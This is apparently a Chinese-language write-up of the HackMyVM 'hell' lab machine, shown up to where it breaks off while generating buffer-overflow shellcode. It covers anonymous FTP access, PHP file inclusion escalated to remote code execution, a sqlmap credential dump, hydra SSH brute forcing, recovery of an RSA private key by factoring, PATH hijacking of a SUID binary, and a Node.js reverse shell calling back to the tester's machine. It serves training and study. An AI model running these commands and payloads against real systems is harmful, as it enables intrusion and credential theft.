---
date: 2025-04-01T11:30:15+08:00
title : 'HackMyVM-hell'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sVC -O 192.168.31.10 -p 21,22,80 -o nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-04-01 00:23 EDT
Nmap scan report for hell (192.168.31.10)
Host is up (0.00080s latency).

PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.5
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_-rw-r--r--    1 0        0             256 Feb 16  2023 flag.txt
| ftp-syst:
|   STAT:
| FTP server status:
|      Connected to ::ffff:192.168.31.187
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 1
|      vsFTPd 3.0.5 - secure, fast, stable
|_End of status
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.1 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 84:9f:33:ed:c5:e2:11:ff:20:7d:0e:d5:31:1a:f0:08 (ECDSA)
|_  256 b8:bc:0e:e3:84:af:21:ee:fb:cc:93:41:7d:9b:54:75 (ED25519)
80/tcp open  http    Apache httpd 2.4.52
|_http-server-header: Apache/2.4.52 (Ubuntu)
|_http-title: 401 Unauthorized
| http-auth:
| HTTP/1.1 401 Unauthorized\x0D
|_  Basic realm=Restricted Content
MAC Address: 08:00:27:A4:ED:E7 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: Host: 172.17.0.2; OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 8.57 seconds

$ lftp 192.168.31.10 -u anonymous
```

密码:

```text
lftp anonymous@192.168.31.10:~> ls -la
drwxr-xr-x    2 0        115          4096 Feb 16  2023 .
drwxr-xr-x    2 0        115          4096 Feb 16  2023 ..
-rw-r--r--    1 0        0              34 Feb 16  2023 .passwd
-rw-r--r--    1 0        0             256 Feb 16  2023 flag.txt

lftp anonymous@192.168.31.10:/> get flag.txt
256 bytes transferred
lftp anonymous@192.168.31.10:/> exit

$ cat .passwd

The password is: webserver2023!

$ cat flag.txt

▄▀█ █▄ █ █▀█ █▄ █ █▄█ █▀▄▀█ █▀█ █ █ █▀
█▀█ █ ▀█ █▄█ █ ▀█  █  █ ▀ █ █▄█ █▄█ ▄█

Flag 1: HELL{4N0NYM0U5_15_7H3_B357_U53R}
```

祖传脚本

```text
$ cat exp.py
from itertools import product

def generate_brute_dict(file1_path, file2_path, output_path):
    with open(file1_path, 'r') as f1, open(file2_path, 'r') as f2:
        usernames = [line.strip() for line in f1]
        passwords = [line.strip() for line in f2]

    with open(output_path, 'w') as out_file:
        for user, pwd in product(usernames, passwords):
            out_file.write(f"{user}:{pwd}\n")

if __name__ == "__main__":
    output_file = "/home/dingtom/w.txt"
    user_file = "/usr/share/wordlists/seclists/Usernames/Names/names.txt"
    pass_file = "/home/dingtom/passwd"

    generate_brute_dict(user_file, pass_file, output_file)
```

print(f"[+] 爆破字典已生成到 {output_file}")

```text
$ echo 'YmVpbHVsOndlYnNlcnZlcjIwMjMh' | base64 -d
beilul:webserver2023!


Flag 2: HELL{BRUT3_F0RC3_M4Y_B3_4N_0P710N}
```

切换的时候注意一下 URL

```text
http://192.168.31.10/index.php?profile=eddiedota.html
http://192.168.31.10/index.php?profile=xdann1.html

$ curl http://192.168.31.10/index.php?profile=../../../../../../../../etc/passwd -H 'Authorization: Basic YmVpbHVsOndlYnNlcnZlcjIwMjMh' 失败
$ curl http://192.168.31.10/index.php?profile=....//....//....//....//....//etc/passwd -H 'Authorization: Basic YmVpbHVsOndlYnNlcnZlcjIwMjMh' 失败

$ curl http://192.168.31.10/index.php?profile=file:///etc/passwd -H 'Authorization: Basic YmVpbHVsOndlYnNlcnZlcjIwMjMh'
...
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/bin/bash
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
```

成功

```text
$ curl http://192.168.31.10/index.php?profile=php://filter/read=convert.base64-encode/resource=index.php -H 'Authorization: Basic YmVpbHVsOndlYnNlcnZlcjIwMjMh'
PCFkb2N0eXBlIGh0bWw+CjxodG1sIGxhbmc9ImVuLVVTIj4KICA8aGVhZD4KICAgIDxtZXRhIGNoYXJzZXQ9InV0Zi04Ij4KICAgIDxtZXRhIGh0dHAtZXF1aXY9IlgtVUEtQ29tcGF0aWJsZSIgY29udGVudD0iSUU9ZWRnZSI+Cgo8dGl0bGU+UHJvZmlsZXM8L3RpdGxlPgo8bGluayByZWw9InNob3J0Y3V0IGljb24iIHR5cGU9ImltYWdlL3BuZyIgc2l6ZXM9IjY0eDY0IiBocmVmPSJodHRwczovL2F2YXRhcnMuZ2l0aHVidXNlcmNvbnRlbnQuY29tL3UvOTU4OTk1NDg/dj00Ij4KPGxpbmsgaHJlZj0iaHR0cHM6Ly9mb250cy5nb29nbGVhcGlzLmNvbS9jc3M/ZmFtaWx5PU9wZW4rU2Fuczo0MDAsNzAwIiByZWw9InN0eWxlc2hlZXQiPjxsaW5rIHJlbD0ic3R5bGVzaGVldCIgaHJlZj0iaHR0cHM6Ly9nYXRvZ2FtZXIxMTU1LmdpdGh1Yi5pby9hZG1pbi9zdHlsZS5jc3MiPgo8L2hlYWQ+Cgo8Ym9keT4KPGJvZHkgY2xhc3M9ImFsaWduIj4KCjw/cGhwCiAgICBlY2hvICLiloTiloDilojigIPilojilpHilojigIPiloDilojiloDigIPilojilpHilojigIPilojiloDilojigIPilojiloDilojigIPilojigIPiloDilojigIPiloTiloDilojigIPiloDilojiloDigIPilojigIPilojiloDilojigIPilojiloTilpHilogiOwogICAgZWNobyAiPGJyPiI7CiAgICBlY2hvICLilojiloDilojigIPilojiloTilojigIPilpHilojilpHigIPilojiloDilojigIPilojiloTilojigIPilojiloDiloTigIPilojigIPilojiloTigIPilojiloDilojigIPilpHilojilpHigIPilojigIPilojiloTilojigIPilojilpHiloDilogiOwogICAgZWNobyAiPGJyPjxicj4iOwogICAgZWNobyAiPGNlbnRlcj5GbGFnIDI6IEhFTEx7QlJVVDNfRjBSQzNfTTRZX0IzXzROXzBQNzEwTn08Y2VudGVyPiI7CiAgICBlY2hvICI8YnI+PGJyPiI7Cgo/PgoKPGZvcm0gYWN0aW9uPSJpbmRleC5waHAiIG1ldGhvZD0iZ2V0Ij4KICA8bGFiZWwgZm9yPSJvcHRpb24iPlNlbGVjdCBQcm9maWxlOjwvbGFiZWw+CiAgPHNlbGVjdCBpZD0ib3B0aW9uIiBuYW1lPSJwcm9maWxlIiBvbmNoYW5nZT0idGhpcy5mb3JtLnN1Ym1pdCgpIiBzdHlsZT0iYmFja2dyb3VuZC1jb2xvcjogIzMzMzsgY29sb3I6ICNmZmY7Ij4KICAgIDxvcHRpb24gdmFsdWU9InM0dml0YXIuaHRtbCI+ZGVmYXVsdDwvb3B0aW9uPgogICAgPG9wdGlvbiB2YWx1ZT0iczR2aXRhci5odG1sIj5zNHZpdGFyPC9vcHRpb24+CiAgICA8b3B0aW9uIHZhbHVlPSJlZGRpZWRvdGEuaHRtbCI+RWRkaWVEb3RhPC9vcHRpb24+CiAgICA8b3B0aW9uIHZhbHVlPSJ0eGhha2EuaHRtbCI+VHhoYWthPC9vcHRpb24+CiAgICA8b3B0aW9uIHZhbHVlPSJ4ZGFubjEuaHRtbCI+eERhTk4xPC9vcHRpb24+CiAgICA8b3B0aW9uIHZhbHVlPSJnYXRvZ2FtZXIxMTU1Lmh0bWwiPkdhdG9HYW1lcjExNTU8L29wdGlvbj4KICAgIDxvcHRpb24gdmFsdWU9Im9ueXguaHRtbCI+T05ZWDwvb3B0aW9uPgogICAgPG9wdGlvbiB2YWx1ZT0iMGJmeGdoMHN0Lmh0bWwiPjBiZnhnaDBzdDwvb3B0aW9uPgogIDwvc2VsZWN0Pgo8L2Zvcm0+PGJyPgoKPC9ib2R5Pgo8L2h0bWw+Cgo8P3BocAogICAgJGZpbGUgPSBpc3NldCgkX0dFVFsncHJvZmlsZSddKSA/ICRfR0VUWydwcm9maWxlJ10gOiAnczR2aXRhci5odG1sJzsKCiAgICBpZiAoc3Vic3RyKCRmaWxlLCAwLCAxKSAhPT0gIi8iICYmIHN1YnN0cigkZmlsZSwgMCwgMikgIT09ICIuLiIgJiYgc3Vic3RyKCRmaWxlLCAwLDIpICE9PSAiLi8iICkgewogICAgICAgIGluY2x1ZGUoJGZpbGUpOwogICAgfQoKICAgIGVsc2UgZWNobyAiPGgxPkF0YWNrIGRldGVjdGVkPC9oMT4iOwoKPz4K
```

也成功

```text
$ cat index.php| base64 -d
<!doctype html>
<html lang="en-US">
  <head>
    <meta charset="utf-8">
    <meta http-equiv="X-UA-Compatible" content="IE=edge">

<title>Profiles</title>
<link rel="shortcut icon" type="image/png" sizes="64x64" href="https://avatars.githubusercontent.com/u/95899548?v=4">
<link href="https://fonts.googleapis.com/css?family=Open+Sans:400,700" rel="stylesheet"><link rel="stylesheet" href="https://gatogamer1155.github.io/admin/style.css">
</head>

<body>
<body class="align">

<?php
    echo "▄▀█ █░█ ▀█▀ █░█ █▀█ █▀█ █ ▀█ ▄▀█ ▀█▀ █ █▀█ █▄░█";
    echo "<br>";
    echo "█▀█ █▄█ ░█░ █▀█ █▄█ █▀▄ █ █▄ █▀█ ░█░ █ █▄█ █░▀█";
    echo "<br><br>";
    echo "<center>Flag 2: HELL{BRUT3_F0RC3_M4Y_B3_4N_0P710N}<center>";
    echo "<br><br>";

?>

<form action="index.php" method="get">
  <label for="option">Select Profile:</label>
  <select id="option" name="profile" onchange="this.form.submit()" style="background-color: #333; color: #fff;">
    <option value="s4vitar.html">default</option>
    <option value="s4vitar.html">s4vitar</option>
    <option value="eddiedota.html">EddieDota</option>
    <option value="txhaka.html">Txhaka</option>
    <option value="xdann1.html">xDaNN1</option>
    <option value="gatogamer1155.html">GatoGamer1155</option>
    <option value="onyx.html">ONYX</option>
    <option value="0bfxgh0st.html">0bfxgh0st</option>
  </select>
</form><br>

</body>
</html>

<?php
    $file = isset($_GET['profile']) ? $_GET['profile'] : 's4vitar.html';

    if (substr($file, 0, 1) !== "/" && substr($file, 0, 2) !== ".." && substr($file, 0,2) !== "./" ) {
        include($file);
    }

    else echo "<h1>Atack detected</h1>";

?>

$ python3 re/php-filter-reverse.py -H 'Authorization: Basic YmVpbHVsOndlYnNlcnZlcjIwMjMh' -r 192.168.31.187 1234 'http://192.168.31.10/index.php?profile='

(remote) www-data@572ecc17d5b2:/var/www/html$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

(remote) www-data@572ecc17d5b2:/var/www/html$ cat flag.txt

█   █▀▀ █ ▀█ █▀█ █▀▀ █▀▀
█▄▄ █▀  █ █▄ █▀▄ █▄▄ ██▄

Flag 3: HELL{LF1_F1LT7R_CH41N_G3N3R4T0R}
```

密码复用

```text
(remote) www-data@572ecc17d5b2:/var/www/html$ su
Password: webserver2023!
root@572ecc17d5b2:/var/www/html# id
uid=0(root) gid=0(root) groups=0(root)

root@572ecc17d5b2:~# cat flag.txt

█▀█ █▀█ █▀█ ▀█▀   █▀█ █▀█   █▄ █ █▀█ ▀█▀
█▀▄ █▄█ █▄█  █    █▄█ █▀▄   █ ▀█ █▄█  █

Flag 4: HELL{CR3D3NT14LS_1N_HTP455WD_3H?}

root@572ecc17d5b2:~# ./fscan -h 172.17.0.1/24

   ___                              _
  / _ \     ___  ___ _ __ __ _  ___| | __
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <
\____/     |___/\___|_|  \__,_|\___|_|\_\
                     fscan version: 1.8.4
start infoscan
(icmp) Target 172.17.0.1      is alive
(icmp) Target 172.17.0.2      is alive
(icmp) Target 172.17.0.3      is alive
[*] Icmp alive hosts len is: 3
172.17.0.1:22 open
172.17.0.1:21 open
172.17.0.3:80 open
172.17.0.2:80 open
172.17.0.1:80 open
172.17.0.3:22 open
[*] alive ports len is: 6
start vulscan
[*] WebTitle http://172.17.0.1         code:401 len:457    title:401 Unauthorized
[*] WebTitle http://172.17.0.2         code:401 len:457    title:401 Unauthorized
[+] ftp 172.17.0.1:21:anonymous
   [->]flag.txt
[*] WebTitle http://172.17.0.3         code:200 len:761    title:""
...

root@572ecc17d5b2:~# ./busybox ifconfig
eth0      Link encap:Ethernet  HWaddr 02:42:AC:11:00:02
          inet addr:172.17.0.2  Bcast:172.17.255.255  Mask:255.255.0.0
          UP BROADCAST RUNNING MULTICAST  MTU:1500  Metric:1
          RX packets:583675 errors:0 dropped:0 overruns:0 frame:0
          TX packets:395876 errors:0 dropped:0 overruns:0 carrier:0
          collisions:0 txqueuelen:0
          RX bytes:101847397 (97.1 MiB)  TX bytes:108919959 (103.8 MiB)

lo        Link encap:Local Loopback
          inet addr:127.0.0.1  Mask:255.0.0.0
          UP LOOPBACK RUNNING  MTU:65536  Metric:1
          RX packets:3969 errors:0 dropped:0 overruns:0 frame:0
          TX packets:3969 errors:0 dropped:0 overruns:0 carrier:0
          collisions:0 txqueuelen:1000
          RX bytes:2728091 (2.6 MiB)  TX bytes:2728091 (2.6 MiB)

$ chisel server --port 4321 --reverse
root@572ecc17d5b2:~# ./chisel client 192.168.31.187:4321 R:2222:172.17.0.3:22 R:8888:172.17.0.3:80 &
[1] 8718
root@572ecc17d5b2:~# 2025/04/01 02:31:48 client: Connecting to ws://192.168.31.187:4321


$ gobuster dir -u http://127.0.0.1:8888/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt --random-agent -x php,txt,html,zip -q -n
/index.html           [Size: 761]
/.html                [Size: 276]
/.php                 [Size: 276]
/admin                [Size: 313] [--> http://127.0.0.1:8888/admin/]
```

尝试 sqlmap 一下

```text
$ sqlmap -u 'http://127.0.0.1:8888/admin/index.php?id=a' --level 5 --batch
...
GET parameter 'id' is vulnerable. Do you want to keep testing the others (if any)? [y/N] N
sqlmap identified the following injection point(s) with a total of 2545 HTTP(s) requests:
---
Parameter: id (GET)
    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: id=a' AND (SELECT 2451 FROM (SELECT(SLEEP(5)))rAcF)-- CDGl
---
...

$ sqlmap -u 'http://127.0.0.1:8888/admin/index.php?id=a' --level 5 --batch --dbs
available databases [3]:
[*] creds
[*] example
[*] information_schema

$ sqlmap -u 'http://127.0.0.1:8888/admin/index.php?id=a' --level 5 --batch -D creds --tables
Database: creds
+-------+
| users |
+-------

$ sqlmap -u 'http://127.0.0.1:8888/admin/index.php?id=a' --level 5 --batch -D creds -T users --columns
+----------+--------------+
| Column   | Type         |
+----------+--------------+
| password | varchar(255) |
| username | varchar(255) |
+----------+--------------+

$ sqlmap -u 'http://127.0.0.1:8888/admin/index.php?id=a' --level 5 --batch -D creds -T users -C username,password --dump
+----------+-------------------+
| username | password          |
+----------+-------------------+
| marco    | beltran48         |
| txhaka   | iamoswe2023!      |
| root     | superrootpassword |
+----------+-------------------+

$ cat pass
marco
txhaka
root
beltran48
iamoswe2023!
superrootpassword

$ hydra -L pass -P pass ssh://127.0.0.1:2222 -I
[2222][ssh] host: 127.0.0.1   login: txhaka   password: iamoswe2023!
```

获得凭据 txhaka:iamoswe2023!

```text
$ ssh txhaka@127.0.0.1 -p 2222
txhaka@283372d965ad:~$ id
uid=1000(txhaka) gid=1000(txhaka) groups=1000(txhaka)

txhaka@283372d965ad:~$ cat flag.txt

█▀ █▀█ █   █   █▄▄ █▀█ █▀█ █   █▀▀ ▄▀█ █▄ █
▄█ ▀▀█ █▄▄ █   █▄█ █▄█ █▄█ █▄▄ ██▄ █▀█ █ ▀█

Flag 5: HELL{7H3_B00L34N_15_4150_4_VU1N}
```

密码复用，前面爆破没有成功是因为没有开启 root 登录

```text
txhaka@283372d965ad:~$ su
Password: superrootpassword

root@283372d965ad:/home/txhaka# id
uid=0(root) gid=0(root) groups=0(root)

root@283372d965ad:~# cat flag.txt

█▀█ █▀█ █▀█ ▀█▀         ▄▀█ █▀▀ ▄▀█ █ █▄ █
█▀▄ █▄█ █▄█  █  ▄ ▄ ▄   █▀█ █▄█ █▀█ █ █ ▀█

Flag 6: HELL{7H3_5QL1_15_7H3_K3Y}

root@283372d965ad:~# cat message.txt

From: pascualropi@hell.h4u

Hi, I have left ssh credentials in the .enc file, remember to decrypt it with your private rsa key :)

root@283372d965ad:~# cd creds
root@283372d965ad:~/creds# ls -la
total 16
drwxr-xr-x 2 root root 4096 Feb 16  2023 .
drwx------ 1 root root 4096 Feb 16  2023 ..
-rw-r--r-- 1 root root  129 Feb 16  2023 creds.enc
-rw-r--r-- 1 root root  451 Feb 16  2023 public.crt
```

拿到本地来处理一下

```text
root@283372d965ad:~# scp -r creds/ dingtom@192.168.31.187:/home/dingtom
```

提取一下 N（两素数相乘得到的模）和 E（公开指数）

```text
$ cat exp.py
#!/usr/bin/env python3
from Crypto.PublicKey import RSA

with open("public.crt", "r") as f:
    key = RSA.import_key(f.read())
    e = key.e
    n = key.n
print("[+]e==>{}\n[+]n==>{}".format(e,n))

$ python3 exp.py
[+]e==>115728201506489397643589591830500007746878464402967704982363700915688393155096410811047118175765086121588434953079310523301854568599734584654768149408899986656923460781694820228958486051062289463159083249451765181542090541790670495984616833698973258382485825161532243684668955906382399758900023843171772758139
[+]n==>279385031788393610858518717453056412444145495766410875686980235557742299199283546857513839333930590575663488845198789276666170586375899922998595095471683002939080133549133889553219070283957020528434872654142950289279547457733798902426768025806617712953244255251183937835355856887579737717734226688732856105517
```

对 n 进行分解因式

```text
p=138332730979330219856304683346871871770016076664792385217756486565264414883613702355484155067169073708131875489151186473
19766004327241150104265530014047083
q=201965962654304519806134133066947216662284527878164688789843567876520994722309341291582467112996951355410672076462819016
20878148034692171475252446937792199

m=n-(p+q-1)

$ cat exp2.py
#!/usr/bin/python3
from Crypto.PublicKey import RSA

n=279385031788393610858518717453056412444145495766410875686980235557742299199283546857513839333930590575663488845198789276666170586375899922998595095471683002939080133549133889553219070283957020528434872654142950289279547457733798902426768025806617712953244255251183937835355856887579737717734226688732856105517
e=115728201506489397643589591830500007746878464402967704982363700915688393155096410811047118175765086121588434953079310523301854568599734584654768149408899986656923460781694820228958486051062289463159083249451765181542090541790670495984616833698973258382485825161532243684668955906382399758900023843171772758139
p=13833273097933021985630468334687187177001607666479238521775648656526441488361370235548415506716907370813187548915118647319766004327241150104265530014047083
q=20196596265430451980613413306694721666228452787816468878984356787652099472230934129158246711299695135541067207646281901620878148034692171475252446937792199

m=n-(p+q-1)

def egcd(a, b):
    if a == 0:
        return (b, 0, 1)
    else:
        g, y, x = egcd(b % a, a)
        return (g, x - (b // a) * y, y)

def modinv(a, m):
    g, x, y = egcd(a, m)
    if g != 1:
        raise
    else:
        return x % m

d = modinv(e, m)

key = RSA.construct((n, e, d, p, q))
print(key.exportKey().decode())

$ python3 exp2.py
-----BEGIN RSA PRIVATE KEY-----
MIICOQIBAAKBgQGN24SSfsyl/rFafZuCr54aBqEpk9fJDFa78Qnk177LTPwWgJPd
gY6ZZC9w7LWuy9+fSFfDnF4PI3DRPDpvvqmBjQh7jykg7N4FUC5dkqx4gBw+dfDf
ytHR1LeesYfJI6KF7s0FQhYOioCVyYGmNQoplt34bxbXgVvJZUMfBFC6LQKBgQCk
zWwClLUdx08Ezef0+356nNLVml7eZvTJkKjl2M6sE8sHiedfyQ4Hvro2yfkrMObc
EZHPnIba0wZ/8+cgzNxpNmtkG/CvNrZY81iw2lpm81KVmMIG0oEHy9V8RviVOGRW
i2CItuiV3AUIjKXT/TjdqXcW/n4fJ+8YuAMLUCV4ewIgSJiewFB8qwlK2nqa7taz
d6DQtCKbEwXMl4BUeiJVRkcCQQEIH6FjRIVKckAWdknyGOzk3uO0fTEH9+097y0B
A5OBHosBfo0agYxd5M06M4sNzodxqnRtfgd7R8C0dsrnBhtrAkEBgZ7n+h78BMxC
h6yTdJ5rMTFv3a7/hGGcpCucYiadTIxfIR0R1ey8/Oqe4HgwWz9YKZ1re02bL9fn
cIKouKi+xwIgSJiewFB8qwlK2nqa7tazd6DQtCKbEwXMl4BUeiJVRkcCIEiYnsBQ
fKsJStp6mu7Ws3eg0LQimxMFzJeAVHoiVUZHAkA3pS0IKm+cCT6r0fObMnPKoxur
bzwDyPPczkvzOAyTGsGUfeHhseLHZKVAvqzLbrEdTFo906cZWpLJAIEt8SD9
-----END RSA PRIVATE KEY-----

$ python3 exp2.py > key_rsa

root@283372d965ad:~/creds# ls
creds.enc  key_rsa  public.crt
root@283372d965ad:~/creds# openssl pkeyutl -decrypt -inkey key_rsa -in creds.enc

Credentials for ssh in hell:

Username: pascual
Password: vulnwhatsapp123!

$ ssh pascual@192.168.31.10
pascual@192.168.31.10's password: vulnwhatsapp123!
pascual@hell:~$ id
uid=1004(pascual) gid=1004(pascual) groups=1004(pascual)

pascual@hell:~$ cat flag.txt

█▀█ ▄▀█ █▀ █▀▀ █ █ ▄▀█ █   █▀█ █▀█ █▀█ █
█▀▀ █▀█ ▄█ █▄▄ █▄█ █▀█ █▄▄ █▀▄ █▄█ █▀▀ █

Flag 7: HELL{R54C7F7001_OR_M4NU41?}

╔══════════╣ SUID - Check easy privesc, exploits and write perms
╚ https://book.hacktricks.xyz/linux-hardening/privilege-escalation#sudo-and-suid
strace Not Found
-rwsr-xr-x 1 eddie eddie 16K Feb 16  2023 /opt/reports/reports (Unknown SUID binary!)
-rwsr-xr-x 1 root root 35K Mar 23  2022 /usr/bin/fusermount3
-rwsr-xr-x 1 root root 44K Nov 24  2022 /usr/bin/chsh
-rwsr-xr-x 1 root root 40K Nov 24  2022 /usr/bin/newgrp  --->  HP-UX_10.20
-rwsr-xr-x 1 root root 55K Feb 21  2022 /usr/bin/su
-rwsr-xr-x 1 root root 59K Nov 24  2022 /usr/bin/passwd  --->  Apple_Mac_OSX(03-2006)/Solaris_8/9(12-2004)/SPARC_8/9/Sun_Solaris_2.3_to_2.5.1(02-1997)
-rwsr-xr-x 1 root root 72K Nov 24  2022 /usr/bin/chfn  --->  SuSE_9.3/10
-rwsr-xr-x 1 root root 35K Feb 21  2022 /usr/bin/umount  --->  BSD/Linux(08-1996)
-rwsr-xr-x 1 root root 227K Jan 16  2023 /usr/bin/sudo  --->  check_if_the_sudo_version_is_vulnerable
-rwsr-xr-x 1 root root 47K Feb 21  2022 /usr/bin/mount  --->  Apple_Mac_OSX(Lion)_Kernel_xnu-1699.32.7_except_xnu-1699.24.8
-rwsr-xr-x 1 root root 71K Nov 24  2022 /usr/bin/gpasswd
-rwsr-xr-x 1 root root 19K Feb 26  2022 /usr/libexec/polkit-agent-helper-1
-rwsr-xr-x 1 root root 331K Nov 23  2022 /usr/lib/openssh/ssh-keysign
-rwsr-xr-- 1 root messagebus 35K Oct 25  2022 /usr/lib/dbus-1.0/dbus-daemon-launch-helper
-rwsr-xr-x 1 root root 136K Nov 28  2022 /usr/lib/snapd/snap-confine  --->  Ubuntu_snapd<2.37_dirty_sock_Local_Privilege_Escalation(CVE-2019-7304)

pascual@hell:~$ file /opt/reports/reports
/opt/reports/reports: setuid ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=d1b6c948d168422ee65e2906cac08a2217ff8f11, for GNU/Linux 3.2.0, not stripped

pascual@hell:/opt/reports$ scp reports dingtom@192.168.31.187:/home/dingtom/tmp
```

cat 这里可以劫持

```text
pascual@hell:/opt/reports$ echo '/bin/bash' > /tmp/cat
pascual@hell:/opt/reports$ chmod +x /tmp/cat
pascual@hell:/opt/reports$ export PATH=
/tmp:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games:/usr/local/games:/snap/bin
pascual@hell:/opt/reports$ ./reports 1
eddie@hell:/opt/reports$ id
uid=1002(eddie) gid=1004(pascual) groups=1004(pascual)

eddie@hell:/home/eddie$ /bin/cat flag.txt

█▀▀ █▀▄ █▀▄ █ █▀▀ █▀▄ █▀█ ▀█▀ ▄▀█
██▄ █▄▀ █▄▀ █ ██▄ █▄▀ █▄█  █  █▀█

Flag 8: HELL{R3L4T1V3_R0U735_4R3_FUN!}

eddie@hell:/var/mail$ cat eddie

From: ghost@hall.h4u

Hi eddie, can you see my hacked facebook account, I leave you the last password I remember: MySuperSecurePassword123!

eddie@hell:/var/mail$ su ghost
Password: MySuperSecurePassword123!
ghost@hell:/var/mail$ id
uid=1001(ghost) gid=1001(ghost) groups=1001(ghost)

ghost@hell:~$ cat flag.txt

█▀█ █▄▄ █▀▀ ▀▄▀ █▀▀ █ █ █▀█ █▀ ▀█▀
█▄█ █▄█ █▀  █ █ █▄█ █▀█ █▄█ ▄█  █

Flag 9: HELL{B14CKH47_H4CK3R_F4C3B00K_WTF?}

ghost@hell:~$ cat message.txt

From: gatogamer1155@hell.h4u

Hi ghost, just a heads up I created a script in node.js that converts text to hexadecimal, I'll leave it at my home directory for you to try, it's called hex.js :)

ghost@hell:~$ sudo -l
Matching Defaults entries for ghost on hell:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User ghost may run the following commands on hell:
    (gato) /usr/bin/node /home/gato/*

ghost@hell:~$ sudo -u gato /usr/bin/node /home/gato/../../tmp/exp.js
ghost@hell:~$ cat /tmp/exp.js
(function(){
    var net = require("net"),
        cp = require("child_process"),
        sh = cp.spawn("/bin/bash", []);
    var client = new net.Socket();
    client.connect(3211, "192.168.31.187", function(){
        client.pipe(sh.stdin);
        sh.stdout.pipe(client);
        sh.stderr.pipe(client);
    });
    return /a/; // Prevents the Node.js application from crashing
})();
```

不要在家目录里面执行这个命令，会有问题!!!

```text
(remote) gato@hell:/home/gato$ cat flag.txt

█▀▀ ▄▀█ ▀█▀ █▀█ █▀▀ ▄▀█ █▀▄▀█ █▀▀ █▀█ ▄█ ▄█ █▀ █▀
█▄█ █▀█  █  █▄█ █▄█ █▀█ █ ▀ █ ██▄ █▀▄  █  █ ▄█ ▄█

Flag 10: HELL{7H3_5UD03R5_15_N07_4_60D_1D34}

(remote) gato@hell:/home/gato$ find / -perm -u=s -type f 2>/dev/null
/opt/projects/strlen
...

(remote) gato@hell:/opt/projects$ ./strlen 111

█▀ ▀█▀ █▀█ █   █▀▀ █▄ █
▄█  █  █▀▄ █▄▄ ██▄ █ ▀█

[*] String: 111

[+] Length: 3
```

可以看到这里直接复制进去导致了缓冲区溢出

```text
$ checksec strlen
[*] '/mnt/dingtom/shares/temp/strlen'
    Arch:       amd64-64-little
    RELRO:      No RELRO
    Stack:      No canary found
    NX:         NX unknown - GNU_STACK missing
    PIE:        No PIE (0x400000)
    Stack:      Executable
    RWX:        Has RWX segments
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

暂时不是很会 gef,容我学学

```text
$ msf-pattern_create -l 300
Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8Ad9Ae0Ae1Ae2Ae3Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3Af4Af5Af6Af7Af8Af9Ag0Ag1Ag2Ag3Ag4Ag5Ag6Ag7Ag8Ag9Ah0Ah1Ah2Ah3Ah4Ah5Ah6Ah7Ah8Ah9Ai0Ai1Ai2Ai3Ai4Ai5Ai6Ai7Ai8Ai9Aj0Aj1Aj2Aj3Aj4Aj5Aj6Aj7Aj8Aj9


$ msf-pattern_offset -l 300 -q Ai8A
[*] Exact match at offset 264
```

生成一个 shellcode

```text
$ msfvenom -p linux/x64/exec CMD=/bin/bash -f python -v shellcode -b '\x00'
[-] No platform was selected, choosing Msf::Module::Platform::Linux from the payload
[-] No arch selected, selecting arch: x64 from the payload
Found 3 compatible encoders
